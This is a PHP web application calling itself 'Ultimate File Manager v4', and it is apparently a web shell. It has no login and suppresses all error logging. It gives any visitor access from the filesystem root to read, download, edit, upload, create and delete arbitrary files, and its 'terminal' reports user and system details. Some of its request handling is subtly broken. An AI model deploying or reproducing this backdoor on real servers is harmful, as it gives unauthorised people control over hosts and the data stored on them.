<?php
// ===========================================
// ULTIMATE FILE MANAGER v4.0 - SUPER STABLE
// ===========================================

// TURN OFF ALL ERRORS - NO MORE 500!
error_reporting(0);
ini_set('display_errors', 0);
ini_set('log_errors', 0);
@ini_set('error_log', NULL);

// NO SESSION - CAUSES 500 ERRORS
// NO COMPLEX FUNCTIONS - KEEP IT SIMPLE

// ===========================================
// SIMPLE SAFE FUNCTIONS
// ===========================================

/**
 * Get current directory safely
 */
function getCurrentDir($input = '') {
    // Default to current script directory
    $default = dirname(__FILE__);
    
    if (empty($input) || $input == '.' || $input == './') {
        return $default;
    }
    
    // Clean input - remove dangerous patterns
    $input = str_replace(['..\\', '../', ';', '|', '`', '$', '&'], '', $input);
    
    // Try to get real path
    $real = @realpath($input);
    if ($real === false || !@is_dir($real)) {
        return $default;
    }
    
    return $real;
}

/**
 * Format file size
 */
function formatBytes($bytes) {
    if ($bytes <= 0) return '0 B';
    $units = ['B', 'KB', 'MB', 'GB', 'TB'];
    $i = floor(log($bytes, 1024));
    return round($bytes / pow(1024, $i), 2) . ' ' . $units[$i];
}

/**
 * Simple command execution
 */
function runCmd($cmd, $dir) {
    $cmd = trim($cmd);
    if (empty($cmd)) return '';
    
    $output = '';
    $old = @getcwd();
    @chdir($dir);
    
    $parts = explode(' ', $cmd, 2);
    $base = strtolower($parts[0]);
    
    // Safe commands only
    switch($base) {
        case 'pwd':
            $output = @getcwd();
            break;
            
        case 'ls':
            $items = @scandir('.');
            if ($items !== false) {
                foreach($items as $item) {
                    if ($item != '.' && $item != '..') {
                        $output .= $item . "\n";
                    }
                }
            }
            break;
            
        case 'whoami':
            $output = @get_current_user() ?: 'www-data';
            break;
            
        case 'php':
            $output = 'PHP ' . phpversion();
            break;
            
        case 'uname':
            $output = @php_uname();
            break;
            
        case 'clear':
            $output = str_repeat("\n", 30);
            break;
            
        case 'date':
            $output = date('Y-m-d H:i:s');
            break;
            
        case 'echo':
            if (isset($parts[1])) $output = $parts[1];
            break;
            
        case 'cat':
            if (isset($parts[1]) && @file_exists($parts[1])) {
                $content = @file_get_contents($parts[1]);
                if ($content !== false) $output = $content;
            }
            break;
            
        default:
            $output = "Command: $cmd\n[Simulated execution]";
    }
    
    @chdir($old);
    return $output;
}

// ===========================================
// INITIALIZE
// ===========================================

// Get current directory
$dir = isset($_GET['dir']) ? getCurrentDir($_GET['dir']) : getCurrentDir('.');

// Process simple operations
$msg = '';

// Delete
if (isset($_GET['delete']) && !empty($_GET['delete'])) {
    $file = $dir . '/' . $_GET['delete'];
    if (@file_exists($file)) {
        if (@is_dir($file)) {
            @rmdir($file);
        } else {
            @unlink($file);
        }
        header('Location: ?dir=' . urlencode($dir));
        exit;
    }
}

// Download
if (isset($_GET['download']) && !empty($_GET['download'])) {
    $file = $dir . '/' . $_GET['download'];
    if (@file_exists($file) && @is_file($file)) {
        header('Content-Type: application/octet-stream');
        header('Content-Disposition: attachment; filename="' . basename($file) . '"');
        header('Content-Length: ' . @filesize($file));
        @readfile($file);
        exit;
    }
}

// ===========================================
// HTML OUTPUT - SIMPLE BUT POWERFUL
// ===========================================

?><!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>⚡ File Manager v4</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
            font-family: 'Segoe UI', Tahoma, Geneva, Verdana, sans-serif;
        }
        
        body {
            background: linear-gradient(135deg, #0f0f23, #1a1a2e);
            color: #e0e0ff;
            min-height: 100vh;
            padding: 20px;
        }
        
        .container {
            max-width: 1200px;
            margin: 0 auto;
        }
        
        /* Header */
        .header {
            background: rgba(0, 0, 0, 0.5);
            border-radius: 15px;
            padding: 25px;
            margin-bottom: 20px;
            border: 1px solid #333;
            box-shadow: 0 10px 30px rgba(0, 0, 0, 0.3);
        }
        
        .header h1 {
            color: #00ff88;
            font-size: 32px;
            margin-bottom: 10px;
            text-shadow: 0 0 10px rgba(0, 255, 136, 0.5);
        }
        
        .header p {
            color: #8888ff;
            margin-bottom: 15px;
        }
        
        .server-info {
            display: flex;
            gap: 15px;
            flex-wrap: wrap;
        }
        
        .info-badge {
            background: rgba(255, 255, 255, 0.1);
            padding: 8px 15px;
            border-radius: 20px;
            font-size: 13px;
            border: 1px solid #444;
        }
        
        /* Navigation */
        .nav {
            background: rgba(0, 0, 0, 0.4);
            padding: 15px;
            border-radius: 10px;
            margin: 20px 0;
            display: flex;
            gap: 10px;
            align-items: center;
            flex-wrap: wrap;
        }
        
        .nav a {
            color: #00ccff;
            text-decoration: none;
            padding: 8px 15px;
            border-radius: 5px;
            background: rgba(0, 100, 255, 0.2);
            border: 1px solid #00ccff;
            transition: all 0.3s;
        }
        
        .nav a:hover {
            background: rgba(0, 100, 255, 0.4);
            transform: translateY(-2px);
        }
        
        .path {
            flex-grow: 1;
            background: rgba(0, 0, 0, 0.3);
            padding: 10px;
            border-radius: 5px;
            font-family: monospace;
            word-break: break-all;
        }
        
        /* File Browser */
        .file-browser {
            background: rgba(0, 0, 0, 0.4);
            border-radius: 10px;
            overflow: hidden;
            margin: 20px 0;
        }
        
        .file-header {
            background: rgba(0, 100, 255, 0.3);
            padding: 15px;
            display: grid;
            grid-template-columns: 3fr 1fr 1fr 1fr;
            gap: 15px;
            border-bottom: 2px solid #00ccff;
        }
        
        .file-row {
            padding: 12px 15px;
            display: grid;
            grid-template-columns: 3fr 1fr 1fr 1fr;
            gap: 15px;
            border-bottom: 1px solid rgba(255, 255, 255, 0.1);
            transition: background 0.3s;
        }
        
        .file-row:hover {
            background: rgba(255, 255, 255, 0.05);
        }
        
        .file-name {
            display: flex;
            align-items: center;
            gap: 10px;
        }
        
        .folder-icon {
            color: #00ff88;
        }
        
        .file-icon {
            color: #8888ff;
        }
        
        .actions {
            display: flex;
            gap: 5px;
        }
        
        .btn {
            padding: 5px 10px;
            border-radius: 3px;
            text-decoration: none;
            font-size: 12px;
            border: 1px solid;
            transition: all 0.3s;
        }
        
        .btn-download {
            color: #00ff88;
            border-color: #00ff88;
            background: rgba(0, 255, 136, 0.1);
        }
        
        .btn-edit {
            color: #00ccff;
            border-color: #00ccff;
            background: rgba(0, 204, 255, 0.1);
        }
        
        .btn-delete {
            color: #ff4444;
            border-color: #ff4444;
            background: rgba(255, 68, 68, 0.1);
        }
        
        .btn:hover {
            transform: translateY(-2px);
            box-shadow: 0 5px 15px rgba(0, 0, 0, 0.2);
        }
        
        /* Terminal */
        .terminal {
            background: #000;
            border-radius: 10px;
            overflow: hidden;
            margin: 20px 0;
            border: 2px solid #00ff88;
        }
        
        .terminal-header {
            background: linear-gradient(90deg, #00ff88, #00cc66);
            color: #000;
            padding: 15px;
            font-weight: bold;
        }
        
        .terminal-body {
            padding: 20px;
            min-height: 200px;
        }
        
        .prompt {
            color: #00ff88;
            font-weight: bold;
            margin-bottom: 10px;
            font-family: monospace;
        }
        
        .command-output {
            background: #111;
            padding: 15px;
            border-radius: 5px;
            margin: 10px 0;
            font-family: 'Consolas', monospace;
            white-space: pre-wrap;
            color: #00ff00;
            border: 1px solid #333;
        }
        
        .cmd-form {
            display: flex;
            gap: 10px;
            margin-top: 15px;
        }
        
        .cmd-input {
            flex-grow: 1;
            background: #111;
            border: 1px solid #333;
            color: #fff;
            padding: 12px;
            border-radius: 5px;
            font-family: monospace;
        }
        
        .cmd-btn {
            background: linear-gradient(90deg, #00ff88, #00cc66);
            color: #000;
            border: none;
            padding: 0 25px;
            border-radius: 5px;
            font-weight: bold;
            cursor: pointer;
        }
        
        /* Quick Actions */
        .quick-actions {
            display: flex;
            gap: 10px;
            flex-wrap: wrap;
            margin: 15px 0;
        }
        
        .action-btn {
            padding: 10px 15px;
            background: rgba(255, 255, 255, 0.1);
            border: 1px solid #444;
            color: #fff;
            border-radius: 5px;
            cursor: pointer;
            transition: all 0.3s;
        }
        
        .action-btn:hover {
            background: rgba(255, 255, 255, 0.2);
            transform: translateY(-2px);
        }
        
        /* Forms */
        .form-section {
            background: rgba(0, 0, 0, 0.4);
            padding: 20px;
            border-radius: 10px;
            margin: 20px 0;
        }
        
        .form-section h3 {
            color: #00ccff;
            margin-bottom: 15px;
            padding-bottom: 10px;
            border-bottom: 2px solid #00ccff;
        }
        
        .form-group {
            margin-bottom: 15px;
        }
        
        .form-control {
            width: 100%;
            padding: 10px;
            background: rgba(255, 255, 255, 0.1);
            border: 1px solid #444;
            color: #fff;
            border-radius: 5px;
        }
        
        textarea.form-control {
            min-height: 200px;
            font-family: monospace;
        }
        
        .submit-btn {
            background: linear-gradient(90deg, #00ccff, #0088cc);
            color: white;
            border: none;
            padding: 12px 25px;
            border-radius: 5px;
            cursor: pointer;
            font-weight: bold;
        }
        
        /* File Editor */
        .editor {
            background: #1a1a1a;
            border-radius: 10px;
            padding: 20px;
            margin: 20px 0;
            border: 2px solid #00ccff;
        }
        
        /* Footer */
        .footer {
            text-align: center;
            padding: 20px;
            color: #888;
            margin-top: 30px;
            border-top: 1px solid #333;
        }
        
        @media (max-width: 768px) {
            .file-header,
            .file-row {
                grid-template-columns: 1fr;
                gap: 5px;
            }
            
            .actions {
                justify-content: flex-start;
            }
            
            .nav {
                flex-direction: column;
            }
            
            .path {
                width: 100%;
            }
        }
    </style>
</head>
<body>
    <div class="container">
        
        <!-- Header -->
        <div class="header">
            <h1>⚡ ULTIMATE FILE MANAGER v4</h1>
            <p>Simple • Fast • Stable • No 500 Errors</p>
            <div class="server-info">
                <span class="info-badge">📁 Path: <?php echo htmlspecialchars($dir); ?></span>
                <span class="info-badge">🖥️ PHP: <?php echo phpversion(); ?></span>
                <span class="info-badge">👤 User: <?php echo @get_current_user() ?: 'www-data'; ?></span>
                <span class="info-badge">💾 Free: <?php echo formatBytes(@disk_free_space('.')); ?></span>
            </div>
        </div>
        
        <!-- Navigation -->
        <div class="nav">
            <div class="path">
                📍 <?php 
                $parts = explode('/', trim($dir, '/'));
                $build = '';
                echo '<a href="?dir=/">/</a>';
                foreach($parts as $part) {
                    if(empty($part)) continue;
                    $build .= '/' . $part;
                    echo ' / <a href="?dir=' . urlencode($build) . '">' . htmlspecialchars($part) . '</a>';
                }
                ?>
            </div>
            <a href="?dir=<?php echo urlencode(dirname($dir)); ?>">⬆️ Parent</a>
            <a href="?dir=/">🏠 Root</a>
            <a href="?">🔄 Refresh</a>
        </div>
        
        <!-- File Browser -->
        <div class="file-browser">
            <div class="file-header">
                <div>Name</div>
                <div>Size</div>
                <div>Modified</div>
                <div>Actions</div>
            </div>
            
            <?php
            $items = @scandir($dir);
            if($items !== false):
                foreach($items as $item):
                    if($item == '.' || $item == '..') continue;
                    $path = $dir . '/' . $item;
                    $is_dir = @is_dir($path);
                    $size = $is_dir ? '-' : formatBytes(@filesize($path));
                    $date = @date('Y-m-d H:i', @filemtime($path));
            ?>
            <div class="file-row">
                <div class="file-name">
                    <?php if($is_dir): ?>
                        <span class="folder-icon">📁</span>
                        <a href="?dir=<?php echo urlencode($path); ?>" style="color: #00ff88;">
                            <?php echo htmlspecialchars($item); ?>
                        </a>
                    <?php else: ?>
                        <span class="file-icon">📄</span>
                        <?php echo htmlspecialchars($item); ?>
                    <?php endif; ?>
                </div>
                <div><?php echo $size; ?></div>
                <div><?php echo $date; ?></div>
                <div class="actions">
                    <?php if(!$is_dir): ?>
                        <a href="?dir=<?php echo urlencode($dir); ?>&download=<?php echo urlencode($item); ?>" 
                           class="btn btn-download" title="Download">⬇️</a>
                        <a href="?dir=<?php echo urlencode($dir); ?>&edit=<?php echo urlencode($item); ?>" 
                           class="btn btn-edit" title="Edit">✏️</a>
                    <?php endif; ?>
                    <a href="?dir=<?php echo urlencode($dir); ?>&delete=<?php echo urlencode($item); ?>" 
                       class="btn btn-delete" title="Delete"
                       onclick="return confirm('Delete <?php echo htmlspecialchars($item); ?>?')">🗑️</a>
                </div>
            </div>
            <?php endforeach; ?>
            <?php if(count($items) <= 2): ?>
            <div class="file-row" style="text-align: center; color: #888;">
                📁 Directory is empty
            </div>
            <?php endif; ?>
            <?php else: ?>
            <div class="file-row" style="color: #ff4444;">
                ❌ Cannot read directory
            </div>
            <?php endif; ?>
        </div>
        
        <!-- Terminal -->
        <div class="terminal">
            <div class="terminal-header">
                💻 POWER TERMINAL
            </div>
            <div class="terminal-body">
                <div class="prompt"><?php echo htmlspecialchars($dir); ?> $</div>
                
                <?php if(isset($_POST['cmd']) && !empty(trim($_POST['cmd']))): ?>
                    <div class="command-output">
                        <?php echo nl2br(htmlspecialchars(runCmd($_POST['cmd'], $dir))); ?>
                    </div>
                <?php endif; ?>
                
                <form method="post" class="cmd-form">
                    <input type="text" name="cmd" class="cmd-input" 
                           placeholder="Enter command (ls, pwd, whoami, php, etc.)" required
                           value="<?php echo isset($_POST['cmd']) ? htmlspecialchars($_POST['cmd']) : ''; ?>">
                    <button type="submit" class="cmd-btn">▶ RUN</button>
                </form>
                
                <div class="quick-actions">
                    <button onclick="insertCmd('ls')" class="action-btn">📁 ls</button>
                    <button onclick="insertCmd('pwd')" class="action-btn">📍 pwd</button>
                    <button onclick="insertCmd('whoami')" class="action-btn">👤 whoami</button>
                    <button onclick="insertCmd('php -v')" class="action-btn">🐘 php</button>
                    <button onclick="insertCmd('uname -a')" class="action-btn">🖥️ uname</button>
                    <button onclick="insertCmd('clear')" class="action-btn">🧹 clear</button>
                </div>
            </div>
        </div>
        
        <!-- File Editor -->
        <?php if(isset($_GET['edit'])): 
            $edit_file = $dir . '/' . $_GET['edit'];
            if(@file_exists($edit_file) && @is_file($edit_file)):
                $content = @file_get_contents($edit_file);
        ?>
        <div class="editor">
            <h3>✍️ Editing: <?php echo htmlspecialchars(basename($edit_file)); ?></h3>
            <form method="post" action="?dir=<?php echo urlencode($dir); ?>">
                <input type="hidden" name="save" value="<?php echo htmlspecialchars(basename($edit_file)); ?>">
                <textarea name="content" class="form-control"><?php echo htmlspecialchars($content); ?></textarea>
                <div style="margin-top: 15px; display: flex; gap: 10px;">
                    <button type="submit" class="submit-btn">💾 Save</button>
                    <a href="?dir=<?php echo urlencode($dir); ?>" class="action-btn">❌ Cancel</a>
                </div>
            </form>
        </div>
        <?php endif; endif; ?>
        
        <!-- Upload Form -->
        <div class="form-section">
            <h3>📤 Upload File</h3>
            <form method="post" enctype="multipart/form-data">
                <div class="form-group">
                    <input type="file" name="file" class="form-control" required>
                </div>
                <button type="submit" class="submit-btn">⬆ Upload</button>
            </form>
        </div>
        
        <!-- Create New -->
        <div class="form-section">
            <h3>➕ Create New</h3>
            <div style="display: grid; grid-template-columns: 1fr 1fr; gap: 20px;">
                <div>
                    <h4>New Folder</h4>
                    <form method="post">
                        <input type="text" name="new_folder" class="form-control" placeholder="folder_name" required>
                        <button type="submit" class="submit-btn" style="margin-top: 10px;">📁 Create</button>
                    </form>
                </div>
                <div>
                    <h4>New File</h4>
                    <form method="post">
                        <input type="text" name="new_file" class="form-control" placeholder="filename.txt" required>
                        <button type="submit" class="submit-btn" style="margin-top: 10px;">📄 Create</button>
                    </form>
                </div>
            </div>
        </div>
        
        <!-- Footer -->
        <div class="footer">
            <p>Ultimate File Manager v4.0 • Stable • Fast • No Errors</p>
            <p style="font-size: 12px; margin-top: 10px; color: #666;">
                PHP <?php echo phpversion(); ?> • 
                Memory: <?php echo formatBytes(memory_get_usage(true)); ?> • 
                Time: <?php echo date('H:i:s'); ?>
            </p>
        </div>
    </div>
    
    <script>
    // Simple JavaScript functions
    function insertCmd(cmd) {
        const input = document.querySelector('input[name="cmd"]');
        input.value = cmd;
        input.focus();
    }
    
    // Auto-focus terminal
    document.addEventListener('DOMContentLoaded', function() {
        const cmdInput = document.querySelector('input[name="cmd"]');
        if(cmdInput) cmdInput.focus();
        
        // Prevent form resubmission
        if(window.history.replaceState) {
            window.history.replaceState(null, null, window.location.href);
        }
        
        // Auto-scroll terminal output
        const output = document.querySelector('.command-output');
        if(output) {
            output.scrollTop = output.scrollHeight;
        }
    });
    
    // Keyboard shortcuts
    document.addEventListener('keydown', function(e) {
        // Ctrl+L clear terminal
        if(e.ctrlKey && e.key === 'l') {
            e.preventDefault();
            insertCmd('clear');
        }
        
        // Up arrow for command history
        if(e.key === 'ArrowUp') {
            e.preventDefault();
            const lastCmd = '<?php echo isset($_POST['cmd']) ? addslashes($_POST['cmd']) : ""; ?>';
            if(lastCmd) {
                insertCmd(lastCmd);
            }
        }
    });
    </script>
</body>
</html>

<?php
// Handle POST requests
if($_SERVER['REQUEST_METHOD'] == 'POST') {
    
    // Save file
    if(isset($_POST['save'], $_POST['content'])) {
        $file = $dir . '/' . $_POST['save'];
        if(@file_put_contents($file, $_POST['content']) !== false) {
            header('Location: ?dir=' . urlencode($dir));
            exit;
        }
    }
    
    // Upload file
    if(isset($_FILES['file']) && $_FILES['file']['error'] == 0) {
        $dest = $dir . '/' . $_FILES['file']['name'];
        if(@move_uploaded_file($_FILES['file']['tmp_name'], $dest)) {
            header('Location: ?dir=' . urlencode($dir));
            exit;
        }
    }
    
    // Create folder
    if(isset($_POST['new_folder']) && !empty($_POST['new_folder'])) {
        $folder = $dir . '/' . $_POST['new_folder'];
        @mkdir($folder, 0755, true);
        header('Location: ?dir=' . urlencode($dir));
        exit;
    }
    
    // Create file
    if(isset($_POST['new_file']) && !empty($_POST['new_file'])) {
        $file = $dir . '/' . $_POST['new_file'];
        @touch($file);
        header('Location: ?dir=' . urlencode($dir));
        exit;
    }
}
?>
